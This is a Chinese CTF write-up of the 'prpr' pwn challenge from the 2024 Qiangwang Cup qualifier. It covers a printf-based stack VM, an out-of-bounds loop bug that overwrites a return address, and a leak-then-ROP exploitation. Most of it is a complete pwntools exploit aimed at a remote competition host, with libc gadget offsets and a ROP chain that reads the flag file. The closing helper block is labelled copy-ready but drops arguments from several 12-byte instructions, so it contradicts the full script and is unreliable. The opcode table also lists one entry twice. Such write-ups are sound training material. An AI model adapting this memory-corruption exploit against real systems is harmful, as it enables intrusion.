---
赛事: 强网杯（第八届）
年份: 2024
阶段: 初赛（线上赛，2024-11-02 起，赛程 32 小时）
题目: prpr
方向: Pwn
来源: https://github.com/CTF-Archives/2024-qwbs8, https://blog.xmcve.com/2024/11/04/强网杯2024-Writeup
抓取时间: 2026-12-13
完整度: 完整
---

# prpr（Pwn · 强网杯 2024 初赛）

## 题面

> NOne

## 分析

`prpr`（22656 字节）用一组注册到 `printf` 的处理函数实现了一个**栈式虚拟机**：`%U` push、`%A` add、`%y` print、`%a` 读整数、`%g` call、`%n` return、`%N` jmp 等等。虚拟机指令片段位于文件偏移 **0x3140**，每条指令 12 字节。

### 指令解码

```python
code = content[0x3140:0x3140+250*12]
for i in range(250):
    opcode = code[i*12+1]
    if opcode == ord('#'):
        opcode = code[i*12+2]      # '#' 前缀表示立即数型指令，不改变 sp
    arg = ord(code[i*12+8])
```

操作码映射：

```
O=release  A=add      C=and      D=mem[offset]&=pop()   E=or
F=mem[offset]|=pop()  G=xor      H=mem[offset]^=pop()   i=mul
J=shl      K=shr      r=greater  M=eq   N=jmp   S=jnz  T=jz
U=push     V=load     k=push_r   X=store  Y=pop_r
Y=pop_r    y=print pop()         a=push getint()
b=print mem[pop()]    c=read mem[pop()]   f=dec sp
n=return   x=exit_    g=call
```

翻译出来的 250 条指令构成 6 个功能：

- 功能 1：`mem[mem_idx] &= 输入字符` 之后打印；
- 功能 2：逐字节 and；
- 功能 3：单值 xor；
- 功能 4：逐字节 xor（`push 62 / push_r4 / greater` 把 size 限制在 `64*4 = 0x100`）；
- 功能 5：单值 or；
- 功能 6：逐字节 or。

### 漏洞

`mem_and` / `mem_xor` / `mem_or` 三个函数的**循环终止条件写错**：只要字符串没被 `\0` 截断，循环就会继续，把后面的数据一起改掉。memory 结构体数据区只有 `0x100`，向下越界就能覆盖 `return_addr`。

关键细节：功能 1/3/5 的起始位置**往前挪了 4 字节**（buf 只 0~252 有效），而功能 4 的逐字节 xor 用的 mem 没有这个前偏移，能写满 252~256 —— 所以先用功能 4 把 buf 填满，再用功能 3 触发「不截断」越界，覆盖 `return_addr`。

**覆盖成 50 而不是 60**：`50` 是 `call 60` 这条指令（此时 `r5 = 0x40`）。之所以不直接写 60，是因为 `return` 会让 `mem_idx--`、而 `call` 会让 `mem_idx++`，必须让 `mem_idx` 保持在检查范围内。之后 60/61/62（`push getint(); push_r5; mem[pop()]=pop()`）就能把 `return_addr` 改成任意值 ⇒ **PC 完全可控** ⇒ 伪造 VM 指令结构体。

### 三阶段利用

1. 泄 heap / elf：`elf_base = 泄漏值 - 0x2750`、`memory_base = heap_addr - 0x65CC`；`print_mem_ptr_off` 本地 `-0x19D4`、远程 `-0x15C4`。用 `or_content_seq(0xfe, 0xfc, '-1')` 先把 buf 填满，再 `xor_content(0x68, 0xfc, payload)`（payload 每字节先异或 0x68），`code.ljust(0xfc, b'a')`。
2. 把 ROP 读进新 memory，改写 `regs` 指针 + `push_r` 实现任意地址读。
3. 读 `environ` 得栈地址，`run_func_return_stack = stack_addr - 0x2610`；用 `pop_r` 写 `rop_addr`（`rop_addr = heap_addr - 0x64c8`、`flag_addr = heap_addr - 0x6440 + 8`）+ `pop_rsp` 跳过去执行 ROP。

libc 2.39 的 gadgets：`syscall +0x11BA5F`、`pop_rax +0xdd237`、`pop_rsp +0x3c058`、`pop_rdi +0x10f75b`、`pop_rsi +0x1afc86`、`mov_edx +0xf9de8`。

## 完整 exp（xmcve）

```
from pwn import *

context.log_level = 'debug'
LOCAL = False

elf = ELF('./prpr')

if LOCAL:
   sh = process('./prpr')
   libc = ELF('./libc-2.39.so')
   
else:
   sh = remote('8.147.129.74',38943)
   libc = ELF('./libc-2.39.so')

def and_content(and_key,size,content):
   sh.sendline('1')
   sh.sendline(str(and_key))
   sh.sendline('%d' % (size / 4))
   sh.send(content)

def and_content_seq(and_key,size,content):
   sh.sendline('2')
   sh.sendline(str(and_key))
   sh.sendline('%d' % (size // 4))
   for i in range(size//4+1):
      sh.sendline(str(ord(content[i])))

def xor_content(xor_key,size,content):
   sh.sendline('3')
   sh.sendline(str(xor_key))
   sh.sendline('%d' % (size / 4))
   sh.send(content)

def xor_content_seq(xor_key,size,content):
   sh.sendline('4')
   sh.sendline(str(xor_key))
   sh.sendline('%d' % (size // 4))
   for i in range(size//4+1):
      sh.sendline(str(ord(content[i])))

def or_content(or_key,size,content):
   sh.sendline('5')
   sh.sendline(str(or_key))
   sh.sendline('%d' % (size / 4))
   sh.send(content)

def or_content_seq(or_key,size,data):
   sh.sendline('6')
   sh.sendline(str(or_key))
   sh.sendline('%d' % (size // 4))
   for i in range(size//4+1):
      sh.sendline(data)

def push(x):
   if x < 0:
      x = x + 0x100000000
   return b'%U'.ljust(8,b'\x00') + p32(x)

def load_into_stack():
   return b'%#V'.ljust(8,b'\x00') + p32(0)
def store_into_mem():
   return b'%#X'.ljust(8,b'\x00') + p32(0)

def print_sp_value():
   return b'%y'.ljust(8,b'\x00') + p32(0)

def call(x):
   if x < 0:
      x = x + 0x100000000
   return b'%g'.ljust(8,b'\x00') + p32(x)

def jmp(x):
   if x < 0:
      x = x + 0x100000000
   return b'%N'.ljust(8,b'\x00') + p32(x)

def input_sp():
   return b'%a'.ljust(8,b'\x00') + p32(0)

def read_mem():
   return b'%c'.ljust(8,b'\x00') + p32(0)

def print_mem():
   return b'%b'.ljust(8,b'\x00') + p32(0)

def retn():
   return b'%n'.ljust(8,b'\x00') + p32(0)

def push_r(idx):
   return b'%k'.ljust(8,b'\x00') + p32(idx)

def pop_r(idx):
   return b'%Y'.ljust(8,b'\x00') + p32(idx)

code = b'a'*0x8

code += call(int(-0x65cc/12+1)) 

code += push(-0x10c4//4) + load_into_stack()
code += print_sp_value()
code += push(-0x10c4//4+1) + load_into_stack()
code += print_sp_value()

if LOCAL:
   print_mem_ptr_off = -0x19D4 
else:
   print_mem_ptr_off = -0x15C4 

code += push(print_mem_ptr_off//4) + load_into_stack()
code += print_sp_value()
code += push(print_mem_ptr_off//4+1) + load_into_stack()
code += print_sp_value()

code += input_sp()

code += input_sp()
code += load_into_stack()
code += print_sp_value()

code += push(0xec) + read_mem()
code += jmp(int(-0x65cc/12+3))

code = code.ljust(0xfc,b'a')

payload = b''
for x in code:
   payload += p8(x ^ 0x68)

sh.recvuntil('___')
or_content_seq(0xfe,0xfc,'-1')

xor_content(0x68,0xfc,payload)

sh.sendline(str(-0x65cc/12))
sh.recvuntil('aaaaaaaa%g\n')
heap_addr = (int(sh.recvuntil('\n',drop = True)) & 0xffffffff) | ((int(sh.recvuntil('\n',drop = True)) & 0xffffffff) << 32)
elf_base = ((int(sh.recvuntil('\n',drop = True)) & 0xffffffff) | ((int(sh.recvuntil('\n',drop = True)) & 0xffffffff) << 32)) - 0x2750
free_got_addr = elf_base + elf.got['free']
memory_base = heap_addr - 0x65CC
print('heap_addr=',hex(heap_addr))
print('memory_base=',hex(memory_base))
print('elf_base=',hex(elf_base))

sh.sendline(str((free_got_addr - memory_base)//4))
free_addr_low = int(sh.recvuntil('\n',drop = True)) & 0xffffffff
print('free_addr_low=',hex(free_addr_low))

code = b'a'*0x8
code += push(0xfc) + read_mem()
code += retn()

code += input_sp()
code += load_into_stack()
code += print_sp_value()
code += call(int(-0x65cc/12)) 

code += input_sp()
code += push(-0x10b4//4) + store_into_mem()
code += input_sp()
code += push(-0x10b4//4+1) + store_into_mem()
code += push_r(0) 
code += print_sp_value()
'''code += push_r(1) #leak stack_addr
code += print_sp_value()
'''

code += push(0xd4) + read_mem()
code += jmp(int(-0x65cc/12))

code = code.ljust(0xec,b'a')
sh.sendline(code)

raw_input()
sh.sendline(str((free_got_addr - memory_base)//4+1))
free_addr = free_addr_low | ((int(sh.recvuntil('\n',drop = True)) & 0xffffffff) << 32)
libc_base = free_addr - libc.sym['free']
open_addr = libc_base + libc.sym['open']
read_addr = libc_base + libc.sym['read']
write_addr = libc_base + libc.sym['write']
gets_addr = libc_base + libc.sym['gets']
puts_addr = libc_base + libc.sym['puts']
environ_addr = libc_base + libc.sym['environ']

syscall = libc_base + 0x11BA5F
pop_rax = libc_base + 0x00000000000dd237
pop_rsp = libc_base + 0x000000000003c058
pop_rdi = libc_base + 0x000000000010f75b

pop_rsi = libc_base + 0x00000000001afc86
mov_edx = libc_base + 0x00000000000f9de8

print('free_addr=',hex(free_addr))
print('libc_base=',hex(libc_base))

rop_addr = heap_addr - 0x64c8
flag_addr = heap_addr - 0x6440 + 8

rop = p64(pop_rdi) + p64(flag_addr) + p64(pop_rsi) + p64(0) + p64(pop_rax) + p64(2) + p64(syscall)
rop += p64(pop_rdi) + p64(3) + p64(pop_rsi) + p64(flag_addr) + p64(mov_edx) + p64(read_addr)
rop += p64(pop_rdi) + p64(1) + p64(pop_rsi) + p64(flag_addr) + p64(write_addr)
rop += b'./flag\x00'
sh.sendline(rop)

print('edit regs ptr')
raw_input()

def pack_int(x):
   if x & 0x80000000 != 0:
      x -= 0x100000000
   return str(x)

sh.sendline(pack_int(environ_addr & 0xffffffff))
sh.sendline(pack_int(environ_addr >> 32))

stack_addr_low = (int(sh.recvuntil('\n',drop = True)) & 0xffffffff)

code = b'a'*0x8 + push_r(1) 
code += print_sp_value()

code += input_sp()
code += push(-0x10b4//4) + store_into_mem()
code += input_sp()
code += push(-0x10b4//4+1) + store_into_mem()

code += push(rop_addr & 0xffffffff)
code += pop_r(2)
code += push(rop_addr >> 32)
code += pop_r(3)
code += push(pop_rsp & 0xffffffff)
code += pop_r(0)
code += push(pop_rsp >> 32)
code += pop_r(1)
code += jmp(1000)

code = code.ljust(0xd4,b'a')
sh.sendline(code)

stack_addr = stack_addr_low | ((int(sh.recvuntil('\n',drop = True)) & 0xffffffff) << 32)
print('stack_addr=',hex(stack_addr))
raw_input()
if LOCAL:
   run_func_return_stack = stack_addr - 0x2610
else:
   run_func_return_stack = stack_addr - 0x2610

sh.sendline(pack_int(run_func_return_stack & 0xffffffff))
sh.sendline(pack_int(run_func_return_stack >> 32))

sh.interactive()
```


## 指令编码辅助函数（照抄可用）

```python
def push(x):            return b'%U'.ljust(8, b'\x00') + p32(x)
def load_into_stack():  return b'%#V'.ljust(8, b'\x00')
def store_into_mem():   return b'%#X'.ljust(8, b'\x00')
def print_sp_value():   return b'%y'.ljust(8, b'\x00')
def call(x):            return b'%g'.ljust(8, b'\x00') + p32(x)
def jmp(x):             return b'%N'.ljust(8, b'\x00') + p32(x)
def input_sp():         return b'%a'.ljust(8, b'\x00')
def read_mem():         return b'%c'.ljust(8, b'\x00')
def print_mem():        return b'%b'.ljust(8, b'\x00')
def retn():             return b'%n'.ljust(8, b'\x00')
def push_r(idx):        return b'%k'.ljust(8, b'\x00') + p32(idx)
def pop_r(idx):         return b'%Y'.ljust(8, b'\x00') + p32(idx)
# 负值调用时传 x + 0x100000000
```

## flag

`flag{a047d3d1864b70518f7666e5231859f5}`（xmcve 题解给出）。
